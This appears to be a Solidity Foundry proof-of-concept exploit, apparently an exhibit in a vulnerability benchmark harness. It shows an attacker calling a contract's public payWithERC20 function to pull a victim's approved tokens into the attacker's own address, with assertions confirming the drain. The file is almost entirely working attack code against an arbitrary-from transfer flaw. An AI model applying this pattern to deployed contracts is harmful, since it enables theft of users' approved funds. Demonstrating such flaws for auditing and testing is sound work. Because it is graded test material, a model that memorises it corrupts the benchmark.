// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 amount = 100e18;
        mockToken.mint(victim, amount);

        // Normal setup: victim approves the protocol to pull payment tokens.
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker directly drains the victim's allowance via the public payWithERC20.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker) - attackerBefore, amount, "attacker did not receive victim funds");
        assertEq(victimBefore - mockToken.balanceOf(victim), amount, "victim was not drained");
    }
}
